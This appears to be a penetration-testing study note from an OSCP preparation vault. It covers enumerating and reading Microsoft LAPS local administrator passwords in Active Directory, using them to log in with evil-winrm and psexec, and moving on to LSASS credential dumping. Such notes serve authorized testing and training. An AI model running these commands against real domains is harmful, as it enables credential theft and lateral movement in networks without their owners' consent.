# LAPS

## When

The domain uses **LAPS** (Local Administrator Password Solution). Local admin passwords are unique, randomized and rotated per machine, and stored in AD attributes that only some accounts can read.

## Goal

Find who can read the LAPS password, read it, and use it to log in as the local Administrator of that host.

## How it works

LAPS stores the local Administrator password in two AD attributes on the computer object:

```text
ms-Mcs-AdmPwd          the password in cleartext
ms-Mcs-AdmPwdExpirationTime   when it rotates
```

Access is controlled by ACLs on those attributes. The interesting part is rarely the password itself: it is **who was delegated access**. If your user is in a delegated group, you can read the local admin password of every managed host.

> Newer environments use **Windows LAPS**, which stores the password in `msLAPS-Password` (encrypted) and `msLAPS-PasswordExpirationTime`. The enumeration logic is the same; the attribute names differ.

## Enumeration

### From Kali

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> -M laps
```

> Dumps the LAPS passwords readable by the account. If the module returns nothing, the account has no read rights, or the domain uses Windows LAPS.

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> --query "(ms-Mcs-AdmPwd=*)" "sAMAccountName ms-Mcs-AdmPwd"
```

> Raw LDAP query for the legacy attribute. Works when the module does not.

### From the host

```powershell
. .\LAPSToolkit.ps1
Get-LAPSComputers
Find-LAPSDelegatedGroups
Find-AdmPwdExtendedRights
```

> `Find-LAPSDelegatedGroups` shows which groups can read the passwords, `Find-AdmPwdExtendedRights` which accounts have extended rights on the attributes. Full reference: [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/LAPSToolkit.ps1|LAPSToolkit.ps1]].

```powershell
Get-DomainObject -Identity <computer> -Properties ms-mcs-admpwd
```

> PowerView, for a single computer. Returns the password only if your account can read it.

### From BloodHound

```text
Edge: ReadLAPSPassword
```

> BloodHound shows which principals can read the LAPS password of which computer. It is the fastest way to see the path.

## Attacks

### 1. Read the password

```shell
nxc ldap <dc> -u '<user>' -p '<pass>' -d <domain> -M laps
```

> The output lists each computer with its password. Copy the one you need.

### 2. Use it

```shell
evil-winrm -i <ip> -u Administrator -p '<laps-password>'
impacket-psexec Administrator:'<laps-password>'@<ip>
```

> The LAPS password is the **local** Administrator password of that single host. It does not work on other machines and it is not a domain credential.

### 3. Escalate from the host

```text
local admin on the host → dump LSASS → reuse the hashes found there
```

> A local admin session often holds the credentials of a domain user who logged on. That is the step from one host to the domain.

## Dangerous Settings

```text
LAPS password readable by a broad group   # every managed host
ms-Mcs-AdmPwd readable by Domain Users    # worst case
Password never rotated                    # same password for years
LAPS not deployed                         # local admin password reused everywhere
```

## Next

| Finding | Go to |
| --- | --- |
| LAPS password read | local admin on that host, then dump LSASS |
| Delegated group found | check if your user is a member |
| No read rights | look for another ACL path in BloodHound |
| Local admin on a host | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/LAPSToolkit.ps1|LAPSToolkit.ps1]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS|LSASS]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
